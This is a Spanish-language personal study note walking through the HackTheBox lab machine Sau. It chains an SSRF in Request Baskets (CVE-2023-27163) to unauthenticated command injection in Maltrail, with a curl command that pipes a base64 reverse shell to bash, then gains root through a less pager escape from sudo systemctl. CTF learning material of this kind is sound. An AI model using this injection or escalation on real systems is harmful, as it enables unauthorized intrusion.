---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/Sau"
formato: máquina
leido: 
aliases:
  - HTB Sau
  - Sau
tags:
  - dominio/web
  - plataforma/linux
---

# @htb-sau

## De qué va

Máquina **Sau** de HackTheBox (Linux, Fácil, retirada). Cadena **web → root**: un **SSRF** (CVE-2023-27163) alcanza un servicio filtrado en `localhost`, ese servicio (Maltrail) tiene **RCE no autenticada**, y el root es un escape de **pager** desde un `sudo systemctl status`.

## Cadena en una línea

`nmap` → 80 **filtrado**, 55555 = **Request Baskets 1.2.1** → **SSRF CVE-2023-27163** crea un basket que reenvía a `http://127.0.0.1:80` → detrás hay **Maltrail v0.53** → **RCE no autenticada** por inyección en el parámetro `username` del login → shell `puma` → `sudo systemctl status trail.service` abre `less` → `!/bin/sh` escapa el **pager** → `root`.

## Foothold — SSRF → Maltrail RCE

> **Técnica:** [[MOC - SSRF]] · [[SSRF - matriz de referencia]] · [[CVE-2023-27163 - Request Baskets SSRF]] · [[Maltrail v0.53 - RCE no autenticada]]
>
> 1. 80 filtrado; 55555 = **Request Baskets 1.2.1**. **CVE-2023-27163:** creo un basket con `forward_url=http://127.0.0.1:80` + proxy on → acceder a `/gpgdps` hace que el server pida el 80 interno. Detrás: **Maltrail v0.53**.
> 2. **RCE** en el login de Maltrail (inyección de comando en `username`):
>    ```bash
>    curl http://10.10.11.224:55555/<basket>/login -d 'username=;`echo <b64_revshell> | base64 -d | bash`'
>    ```
> 3. **Confirma:** shell `puma`; `user.txt`.

^foothold

## Root — escape de pager en sudo systemctl

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] (sudo) · [[Sudo - escape de pager (GTFOBins)]]
>
> 1. `sudo -l` → `NOPASSWD: /usr/bin/systemctl status trail.service`. `systemctl status` pagina la salida con `less`.
> 2. En el pager escribo `!/bin/sh` → shell heredando el `root` del sudo. (Si no pagina, forzar con terminal angosta o sin `PAGER`.)
> 3. **Confirma:** `whoami` → `root`; `root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[SSRF - matriz de referencia]] · [[Sudo - escape de pager (GTFOBins)]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-sau`)
- [ ] Candidato a zettel: **SSRF como pivot a servicio filtrado** — el SSRF no es el objetivo, es el túnel para alcanzar `localhost:80` (Maltrail). Patrón recurrente.
- [ ] Candidato a fila de matriz (`[[Enumeración de privesc Linux - matriz de referencia]]`): **`sudo <cmd> | pager` → `!sh`** (GTFOBins: `systemctl`, `journalctl`, `git`, `man`, etc.). Enlace naranja arriba.

## Notas

Box fácil con dos lecciones limpias. El **SSRF encadenado**: Request Baskets no te da nada por sí mismo, pero reenvía al puerto filtrado donde vive Maltrail — el SSRF es el *acceso*, no el *impacto*. El root es el GTFOBins más repetido: cualquier `sudo` que termine en un **pager** (`less`/`more`) se escapa con `!sh`.
